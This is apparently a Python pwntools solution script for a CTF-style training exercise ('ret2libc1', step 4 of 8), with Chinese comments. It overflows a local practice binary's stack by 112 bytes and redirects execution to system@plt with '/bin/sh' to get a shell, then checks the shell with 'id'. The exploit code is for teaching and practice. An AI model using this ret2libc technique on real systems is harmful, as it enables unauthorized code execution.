#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 基础题 4：ret2libc1
#   题目：secure() 里有 system 调用（参数是 "shell!?"），.rodata 里有 "/bin/sh"。
#   思路：把返回地址改成 system@plt，再按 cdecl 摆好“假返回地址 + 参数”。
import time
from pwn import *
from _ui import title, kv, step, note, result, show_checksec

context.log_level = 'error'
context.binary = elf = ELF('../ret2libc1/ret2libc1')

OFFSET = 112
SYSTEM_PLT = elf.plt['system']
bin_sh = next(elf.search(b'/bin/sh'))

title("4/8", 'ret2libc1 —— 直接调用 system@plt')
show_checksec(elf)
kv("关键地址", 'system@plt=%#x  "/bin/sh"=%#x' % (SYSTEM_PLT, bin_sh))
kv("溢出偏移", "%d 字节" % OFFSET)

step("构造 system(\"/bin/sh\") 的栈帧（32 位参数在栈上）")
note("'A' * %d              填充" % OFFSET)
note("p32(%#x)          system@plt" % SYSTEM_PLT)
note("p32(0xdeadbeef)         假返回地址（system 正常不会返回）")
note("p32(%#x)          system 的参数 = \"/bin/sh\"" % bin_sh)

payload = b'A' * OFFSET + p32(SYSTEM_PLT) + p32(0xdeadbeef) + p32(bin_sh)

io = process(elf.path)
io.recvuntil(b'RET2LIBC >_<\n')

step("发送 payload，共 %d 字节" % len(payload))
io.sendline(payload)

time.sleep(0.3)
step("已进入 shell，执行 id 验证：")
io.sendline(b'echo "===PWNED by ret2libc1==="; id; exit')
result(io.recvall(timeout=5).decode('latin-1'))
